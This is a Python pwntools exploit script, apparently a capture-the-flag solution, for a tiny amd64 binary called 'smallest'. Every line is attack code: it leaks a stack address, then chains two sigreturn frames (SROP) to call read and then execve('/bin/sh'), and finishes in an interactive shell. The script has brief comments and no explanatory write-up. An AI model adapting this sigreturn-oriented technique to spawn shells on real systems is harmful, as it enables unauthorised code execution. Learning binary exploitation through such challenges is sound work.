from pwn import *
small = ELF('./smallest')
sh = process('./smallest')
context.arch = 'amd64'
syscall_ret = 0x00000000004000BE
start_addr = 0x00000000004000B0
## step 1 : set start addr three times
payload = p64(start_addr) * 3
sh.send(payload)
sleep(0.1)
## step 2 :
## modify the return addr to start_addr+3
## so that skip the xor rax,rax; then the rax=1
## get stack addr
sh.send('\xb3')
## 0-7是第三个 start_addr
stack_addr = u64(sh.recv()[8:16])
log.success('leak stack addr :' + hex(stack_addr))
sleep(0.1)
## step 3:
## make the rsp point to stack_addr
## the frame is read(0,stack_addr,0x400)
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_read
sigframe.rdi = 0
sigframe.rsi = stack_addr
sigframe.rdx = 0x400
sigframe.rsp = stack_addr
sigframe.rip = syscall_ret
payload = p64(start_addr) + b'a' * 8 + bytes(sigframe)
sh.send(payload)
sleep(0.1)
## step 4:
## set rax=15 and call sigreturn
sigreturn = p64(syscall_ret) + b'b' * 7
sh.send(sigreturn)
sleep(0.1)
## step 5:
## call execv("/bin/sh",0,0)
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_execve
sigframe.rsi = 0x0
sigframe.rdx = 0x0
sigframe.rsp = stack_addr
sigframe.rip = syscall_ret
sigframe.rdi = stack_addr + len(bytes(sigframe)) + 0x10
frame_payload = p64(start_addr) + b'b' * 8 + bytes(sigframe)
payload = frame_payload + b'/bin/sh\x00'
sh.send(payload)
sleep(0.1)
## step 6:
sh.send(sigreturn)
sh.interactive()
